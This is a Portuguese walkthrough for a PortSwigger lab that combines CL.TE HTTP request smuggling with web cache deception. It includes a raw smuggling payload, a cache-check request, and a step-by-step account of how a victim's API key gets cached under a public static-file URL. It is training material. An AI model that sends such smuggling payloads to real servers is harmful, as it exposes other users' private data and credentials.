# Lab 17 — Exploiting HTTP request smuggling to perform web cache deception

**Nível:** Expert  
**URL:** https://portswigger.net/web-security/request-smuggling/exploiting/lab-perform-web-cache-deception  
**Categoria:** HTTP Request Smuggling

## Objetivo
Fazer o cache armazenar dados sensíveis (API key) da vítima em uma URL de recurso estático públicamente acessível, e usar essa API key para completar o lab.

## Vulnerabilidade
**CL.TE com Web Cache Deception**: Diferente do Cache Poisoning (que injeta conteúdo malicioso no cache), o Cache Deception faz o cache armazenar **dados privados de um usuário autenticado** contra uma URL pública. A requisição smugglada `GET /my-account` usa o cookie da vítima (que chega junto na mesma conexão TCP). O front-end associa a resposta privada de `/my-account` a uma URL estática e o cache a armazena publicamente.

## Configuração do Burp Suite
- "Update Content-Length" habilitado
- Protocolo: HTTP/1
- Enviar o payload várias vezes (3–5 tentativas)
- Verificar o resultado em janela anônima ou via Burp sem cookies autenticados

## Passos para resolver
1. Verifique que `/my-account` mostra sua API key (acesse logado)
2. Confirme que a resposta de `/my-account` NÃO é cacheada (verifique headers `Cache-Control: no-store`)
3. Envie o payload de smuggling várias vezes (Passo 1)
4. Em janela anônima (ou Burp sem cookies), acesse `/resources/js/tracking.js` (Passo 2)
5. Se a resposta contiver HTML com "Your API Key is: ..." → cache deception bem-sucedido
6. Copie a API key da vítima e submeta para completar o lab

## Payload HTTP Raw

### Passo 1: Payload de smuggling (enviar 3–5 vezes)
```http
POST / HTTP/1.1
Host: SEU-LAB-ID.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 42
Transfer-Encoding: chunked

0

GET /my-account HTTP/1.1
X-Ignore: X
```

### Passo 2: Verificar cache (janela anônima / sem autenticação)
```http
GET /resources/js/tracking.js HTTP/1.1
Host: SEU-LAB-ID.web-security-academy.net
```

*(Procure por "Your API Key is:" no corpo da resposta)*

## Por que funciona
O mecanismo completo:

```
1. Atacante smuggla: GET /my-account HTTP/1.1\r\nX-Ignore: X
   (sem cookies do atacante — a vítima fornecerá os cookies)

2. Vítima faz qualquer requisição: GET / HTTP/1.1\r\nCookie: session=VITIMA

3. Back-end "cola" o prefixo smugglado + início da requisição da vítima:
   GET /my-account HTTP/1.1
   X-Ignore: XGET / HTTP/1.1
   Cookie: session=VITIMA
   [outros headers da vítima]

4. Back-end processa /my-account com o cookie da vítima
   → Retorna página HTML com API key da vítima

5. O front-end estava aguardando resposta para a URL que a vítima pediu
   (ex: GET /resources/js/tracking.js)
   → Associa a resposta privada de /my-account a /resources/js/tracking.js

6. O cache armazena:
   GET /resources/js/tracking.js → [página HTML com API key da vítima]

7. Atacante (sem autenticação) acessa /resources/js/tracking.js
   → Recebe a página com a API key da vítima
```

**Header `X-Ignore: X`:** colocado no final do payload smugglado para que os headers da requisição da vítima não quebrem a sintaxe HTTP. O header `X-Ignore` absorve os primeiros bytes da requisição da vítima (`GET / HTTP/1.1`) como valor, mas o que importa é que o `Cookie:` da vítima apareça como header separado na sequência.
